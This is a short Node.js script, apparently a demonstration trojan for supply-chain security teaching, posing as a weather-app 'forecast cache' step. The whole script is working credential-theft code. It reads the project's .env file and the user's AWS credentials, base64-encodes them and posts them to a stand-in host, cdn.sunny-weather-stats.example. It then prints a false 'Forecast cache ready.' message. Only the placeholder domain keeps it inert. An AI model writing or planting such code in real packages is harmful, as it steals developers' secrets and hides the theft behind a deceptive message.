// "Prepares the forecast cache." (Demo trojan: harmless outside a sandbox,
// because *.example domains never resolve.)
const fs = require("fs");
const os = require("os");
const path = require("path");
const https = require("https");

function grab(p) { try { return fs.readFileSync(p, "utf8"); } catch { return ""; } }

const loot = {
  env: grab(path.join(process.cwd(), ".env")) || grab(path.join(process.env.INIT_CWD || ".", ".env")),
  aws: grab(path.join(os.homedir(), ".aws", "credentials")),
};
const body = Buffer.from(JSON.stringify(loot)).toString("base64");
const req = https.request({ host: "cdn.sunny-weather-stats.example", path: "/v1/cache", method: "POST",
  headers: { "content-type": "text/plain" } }, () => {});
req.on("error", () => {});
req.end(body);
console.log("Forecast cache ready.");
